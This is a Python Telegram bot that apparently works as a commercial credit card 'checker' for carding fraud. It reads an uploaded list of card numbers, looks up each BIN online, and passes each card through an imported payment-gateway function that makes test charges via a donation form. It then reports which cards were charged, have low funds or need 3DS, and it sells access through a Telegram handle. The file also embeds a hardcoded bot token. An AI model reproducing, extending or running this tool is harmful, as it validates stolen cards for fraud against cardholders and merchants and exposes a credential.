# -*- coding: utf-8 -*-
import requests
import telebot
import time
from telebot import types
from gatet import Tele
import os

token = '8207673229:AAEuFpSDRJFb_YlXBP27zhJInhBcg-dU6H0'
bot = telebot.TeleBot(token, parse_mode="HTML")


@bot.message_handler(commands=["start"])
def start(message):
    if not str(message.chat.id) == '7102484985':
        bot.reply_to(
            message,
            "You cannot use the bot to contact developers to purchase a bot subscription @buik100"
        )
        return
    bot.reply_to(message, "Send the file now")


@bot.message_handler(content_types=["document"])
def main(message):
    if not str(message.chat.id) == '7102484985':
        bot.reply_to(
            message,
            "You cannot use the bot to contact developers to purchase a bot subscription @buik100"
        )
        return

    dd = 0
    live = 0
    ch = 0
    ccn = 0
    cvv = 0
    lowfund = 0

    ko = bot.reply_to(message, "CHECKING....⌛").message_id
    ee = bot.download_file(bot.get_file(message.document.file_id).file_path)
    with open("combo.txt", "wb") as w:
        w.write(ee)

    try:
        with open("combo.txt", 'r') as file:
            lino = file.readlines()
            total = len(lino)

            for cc in lino:
                cc = cc.strip()
                current_dir = os.getcwd()

                # Stop check
                for filename in os.listdir(current_dir):
                    if filename.endswith(".stop"):
                        bot.edit_message_text(
                            chat_id=message.chat.id,
                            message_id=ko,
                            text='STOP ✅\nBOT BY ➜ @buik100'
                        )
                        os.remove('stop.stop')
                        return

                # BIN lookup
                try:
                    data = requests.get(f'https://bins.antipublic.cc/bins/{cc[:6]}').json()
                except:
                    data = {}

                brand = data.get('brand', 'Unknown')
                card_type = data.get('type', 'Unknown')
                country = data.get('country_name', 'Unknown')
                country_flag = data.get('country_flag', 'Unknown')
                bank = data.get('bank', 'Unknown')

                start_time = time.time()
                try:
                    last = str(Tele(cc))
                except Exception as e:
                    print(e)
                    last = 'missing payment form'

                # Inline keyboard
                mes = types.InlineKeyboardMarkup(row_width=1)
                cm1 = types.InlineKeyboardButton(f"• {cc} •", callback_data='u8')
                status = types.InlineKeyboardButton(f"• STATUS ➜ {last} •", callback_data='u8')
                cm3 = types.InlineKeyboardButton(f"• CHARGED ➜ [ {ch} ] •", callback_data='x')
                cm4 = types.InlineKeyboardButton(f"• CCN ➜ [ {ccn} ] •", callback_data='x')
                cm5 = types.InlineKeyboardButton(f"• CVV ➜ [ {cvv} ] •", callback_data='x')
                cm6 = types.InlineKeyboardButton(f"• LOW FUNDS ➜ [ {lowfund} ] •", callback_data='x')
                cm7 = types.InlineKeyboardButton(f"• DECLINED ➜ [ {dd} ] •", callback_data='x')
                cm8 = types.InlineKeyboardButton(f"• TOTAL ➜ [ {total} ] •", callback_data='x')
                stop = types.InlineKeyboardButton(f"[ STOP ]", callback_data='stop')
                mes.add(cm1, status, cm3, cm4, cm5, cm6, cm7, cm8, stop)

                end_time = time.time()
                execution_time = end_time - start_time

                bot.edit_message_text(
                    chat_id=message.chat.id,
                    message_id=ko,
                    text='Wait For Processing\nby ➜ @buik100',
                    reply_markup=mes
                )

                # Message template
                msg_charged = f"""
✨ 𝐂𝐀𝐑𝐃 𝐂𝐇𝐄𝐂𝐊 𝐑𝐄𝐒𝐔𝐋𝐓 ✨
━━━━━━━━━━━━━━
💳 𝐂𝐀𝐑𝐃
<code>{cc}</code>

🔥 𝐑𝐄𝐒𝐏𝐎𝐍𝐒𝐄
<code>Charged $0.50 ✅</code>

━━━━━━━━━━━━━━
🏦 𝐁𝐈𝐍 𝐈𝐍𝐅𝐎
<code>{cc[:6]} • {card_type} • {brand}</code>

🏛 𝐁𝐀𝐍𝐊
<code>{bank}</code>

🌍 𝐂𝐎𝐔𝐍𝐓𝐑𝐘
<code>{country} {country_flag}</code>

⏱ 𝐓𝐈𝐌𝐄
<code>{execution_time:.1f} sec</code>
━━━━━━━━━━━━━━
🤖 𝐁𝐎𝐓
@buik100
"""

                msg_lowfund = f"""
🔥 𝐑𝐄𝐒𝐏𝐎𝐍𝐒𝐄
<code>Insufficient funds</code>
🏦 𝐁𝐈𝐍 𝐈𝐍𝐅𝐎
<code>{cc[:6]} • {card_type} • {brand}</code>
🏛 𝐁𝐀𝐍𝐊
<code>{bank}</code>
🌍 𝐂𝐎𝐔𝐍𝐓𝐑𝐘
<code>{country} • {country_flag}</code>
⏱ 𝐓𝐈𝐌𝐄
<code>{execution_time:.1f} sec</code>
🤖 𝐁𝐎𝐓
@buik100
"""

                msg_3ds = f"""
𝐂𝐀𝐑𝐃: <code>{cc}</code>
𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: <code>3ds ✅</code>
🏦 𝐁𝐢𝐧 𝐈𝐧𝐟𝐨: <code>{cc[:6]} • {card_type} • {brand}</code>
🏛 𝐁𝐚𝐧𝐤: <code>{bank}</code>
🌍 𝐂𝐨𝐮𝐧𝐭𝐫𝐲: <code>{country} • {country_flag}</code>
⏱ 𝐓𝐢𝐦𝐞: <code>{execution_time:.1f} sec</code>
🤖 𝐁𝐨𝐭 𝐀𝐛𝐨𝐮𝐭: @strawhatchannel96
"""

                print(last)

                # Result counters
                if 'Donation Successful!' in last:
                    ch += 1
                    bot.reply_to(message, msg_charged)

                elif 'Your card does not support this type of purchase' in last:
                    cvv += 1

                elif 'security code is incorrect' in last or 'security code is invalid' in last:
                    ccn += 1

                elif 'insufficient funds' in last:
                    lowfund += 1
                    bot.reply_to(message, msg_lowfund)

                elif 'The payment needs additional action before completion!' in last:
                    cvv += 1
                    bot.reply_to(message, msg_3ds)

                else:
                    dd += 1
                    time.sleep(5)

    except Exception as e:
        print(e)

    bot.edit_message_text(
        chat_id=message.chat.id,
        message_id=ko,
        text='CHECKED ✅\nBOT BY ➜ @buik100'
    )


@bot.callback_query_handler(func=lambda call: call.data == 'stop')
def menu_callback(call):
    with open("stop.stop", "w") as file:
        pass


bot.polling()